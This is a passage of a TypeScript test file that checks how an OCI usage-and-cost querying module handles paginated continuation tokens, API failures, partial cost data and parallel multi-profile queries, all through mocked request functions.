  const ambiguous = aggregateUsageAndCost([usage, { ...usage, skuPartNumber: 'B00002' }], [cost]).lineItems
  assert.deepEqual(ambiguous.map(({ skuPartNumber, quantity, cost }) => [skuPartNumber, quantity, cost]), [
    [usage.skuPartNumber, usage.computedQuantity, null],
    ['B00002', usage.computedQuantity, null],
    [undefined, 0, 5],
  ])
})

test('queryUsageAndCost follows independent USAGE and COST continuation pages', async () => {
  const usage = sampleUsageItems()
  const costs = sampleCostItemsWithOverage()
  const calls: string[] = []
  const requestFn: OciRequestFn = async (_profile, _method, _host, path, body) => {
    const queryType = (body as { queryType: 'USAGE' | 'COST' }).queryType
    calls.push(`${queryType}:${path}`)
    const secondPage = path.includes('?page=')
    if (queryType === 'USAGE') {
      return secondPage
        ? { status: 200, body: usageApiItemsBody(usage.filter((item) => item.skuName === 'Standard - A1')) }
        : {
            status: 200,
            body: usageApiItemsBody(usage.filter((item) => item.skuName !== 'Standard - A1')),
            headers: { 'Opc-Next-Page': 'usage token/2' },
          }
    }
    return secondPage
      ? { status: 200, body: usageApiItemsBody(costs.filter((item) => item.skuName === 'Standard - A1')) }
      : {
          status: 200,
          body: usageApiItemsBody(costs.filter((item) => item.skuName !== 'Standard - A1')),
          headers: { 'opc-next-page': 'cost token/2' },
        }
  }

  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.equal(result.costApiFailed, false)
  assert.equal(result.raw?.usage.length, usage.length)
  assert.equal(result.raw?.cost.length, costs.length)
  assert.equal(result.lineItems.find((item) => item.skuName === 'Standard - A1')?.cost, 4.2)
  assert.ok(calls.includes('USAGE:/20200107/usage?page=usage%20token%2F2'))
  assert.ok(calls.includes('COST:/20200107/usage?page=cost%20token%2F2'))
})

test('queryUsageAndCost follows a continuation token from an empty page', async () => {
  const requestFn: OciRequestFn = async (_profile, _method, _host, path, body) => {
    const queryType = (body as { queryType: 'USAGE' | 'COST' }).queryType
    if (queryType === 'COST') return { status: 200, body: usageApiItemsBody(sampleCostItemsAllFree()) }
    return path.includes('?page=')
      ? { status: 200, body: usageApiItemsBody(sampleUsageItems()) }
      : { status: 200, body: usageApiItemsBody([]), headers: { 'opc-next-page': 'next' } }
  }
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.equal(result.raw?.usage.length, sampleUsageItems().length)
})

test('queryUsageAndCost surfaces a later-page USAGE failure instead of returning partial data', async () => {
  const requestFn: OciRequestFn = async (_profile, _method, _host, path, body) => {
    const queryType = (body as { queryType: 'USAGE' | 'COST' }).queryType
    if (queryType === 'COST') throw new Error('COST must not be queried')
    return path.includes('?page=')
      ? { status: 502, body: '' }
      : {
          status: 200,
          body: usageApiItemsBody(sampleUsageItems().slice(0, 1)),
          headers: { 'opc-next-page': 'next' },
        }
  }
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.equal(result.costApiFailed, true)
  assert.deepEqual(result.lineItems, [])
  assert.match(result.error ?? '', /HTTP 502/)
})

test('queryUsageAndCost discards partial COST pages when a later request fails', async () => {
  const requestFn: OciRequestFn = async (_profile, _method, _host, path, body) => {
    const queryType = (body as { queryType: 'USAGE' | 'COST' }).queryType
    if (queryType === 'USAGE') return { status: 200, body: usageApiItemsBody(sampleUsageItems()) }
    if (path.includes('?page=')) throw new Error('later COST page unavailable')
    return {
      status: 200,
      body: usageApiItemsBody(sampleCostItemsAllFree().slice(0, 1)),
      headers: { 'opc-next-page': 'next' },
    }
  }
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.equal(result.costApiFailed, true)
  assert.ok(result.lineItems.every((item) => item.cost === null))
  assert.deepEqual(result.raw?.cost, [])
})

test('queryUsageAndCost rejects repeated continuation tokens instead of looping forever', async () => {
  const requestFn: OciRequestFn = async (_profile, _method, _host, _path, body) => {
    const queryType = (body as { queryType: 'USAGE' | 'COST' }).queryType
    if (queryType === 'COST') throw new Error('COST must not be queried')
    return {
      status: 200,
      body: usageApiItemsBody([]),
      headers: { 'opc-next-page': 'same-token' },
    }
  }
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.match(result.error ?? '', /repeated opc-next-page token/)
})

test('queryUsageAndCost sets costApiFailed=true and populates `error` when the USAGE API throws (network error)', async () => {
  const requestFn = fakeOciRequest({ USAGE: () => Promise.reject(new Error('connect ETIMEDOUT')) })
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.equal(result.costApiFailed, true)
  assert.deepEqual(result.lineItems, [])
  assert.match(result.error ?? '', /ETIMEDOUT/)
})

test('queryUsageAndCost treats a non-200 USAGE response as a failure (not a thrown error) and never queries COST', async () => {
  let costWasQueried = false
  const requestFn = fakeOciRequest({
    USAGE: { status: 500, body: '' },
    perProfile: (_name, queryType) => {
      if (queryType === 'COST') costWasQueried = true
      return undefined
    },
  })
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.equal(result.costApiFailed, true)
  assert.match(result.error ?? '', /HTTP 500/)
  assert.equal(costWasQueried, false)
})

test('queryUsageAndCost surfaces costApiFailed=true (partial failure) when COST fails but USAGE succeeded, without dropping usage line items', async () => {
  const requestFn = fakeOciRequest({
    USAGE: { status: 200, body: usageApiItemsBody(sampleUsageItems()) },
    COST: { status: 500, body: '' },
  })
  const result = await queryUsageAndCost(TEST_PROFILE, TEST_RANGE, requestFn)
  assert.equal(result.costApiFailed, true)
  assert.equal(result.error, undefined) // distinct from the USAGE-throws case, which does set `error`
  assert.equal(result.lineItems.length, sampleUsageItems().length)
  assert.ok(result.lineItems.every((i) => i.cost === null))
})

test('queryMultiProfile queries every profile in parallel and returns one result per profile, in order', async () => {
  const requestFn = fakeOciRequest({
    USAGE: { status: 200, body: usageApiItemsBody(sampleUsageItems()) },
    COST: { status: 200, body: usageApiItemsBody(sampleCostItemsAllFree()) },
  })
  const profiles: Profile[] = [
    { ...TEST_PROFILE, name: 'A' },
    { ...TEST_PROFILE, name: 'B' },
  ]
  const results = await queryMultiProfile(profiles, TEST_RANGE, requestFn)
  assert.deepEqual(results.map((r) => r.profileName), ['A', 'B'])
  assert.ok(results.every((r) => !r.costApiFailed))
})

test('queryMultiProfile maps a rejected per-profile promise into a costApiFailed result via Promise.allSettled, without failing the whole batch', async () => {
  // queryUsageAndCost catches every I/O error internally, so the only way
  // its own returned promise actually rejects (exercising queryMultiProfile's
  // Promise.allSettled fallback branch, as opposed to queryUsageAndCost's
  // own try/catch) is if the synchronous, unguarded aggregateUsageAndCost()
  // call throws. A non-string skuName in an otherwise-well-formed API
  // response — an unsafe type assertion elsewhere lets this through at
  // runtime — reaches skuName.toLowerCase() and throws a real TypeError.
  const malformedUsageBody = JSON.stringify({
    items: [{ service: 'Compute', skuName: 12345, unit: 'X', computedQuantity: 1, computedAmount: 0, currency: null }],
  })
  const requestFn = fakeOciRequest({
    perProfile: (name, queryType) => {
      if (name === 'BAD' && queryType === 'USAGE') return { status: 200, body: malformedUsageBody }
      return queryType === 'USAGE'
        ? { status: 200, body: usageApiItemsBody(sampleUsageItems()) }
        : { status: 200, body: usageApiItemsBody(sampleCostItemsAllFree()) }
    },
  })
  const profiles: Profile[] = [
    { ...TEST_PROFILE, name: 'GOOD' },
    { ...TEST_PROFILE, name: 'BAD' },
  ]
  const results = await queryMultiProfile(profiles, TEST_RANGE, requestFn)
  assert.equal(results.length, 2)
  const good = results.find((r) => r.profileName === 'GOOD')
  const bad = results.find((r) => r.profileName === 'BAD')
  assert.ok(good && good.costApiFailed === false && good.lineItems.length > 0)
  assert.ok(bad && bad.costApiFailed === true)
  assert.ok(bad!.error) // s.reason.message, mapped by queryMultiProfile's Promise.allSettled branch
})
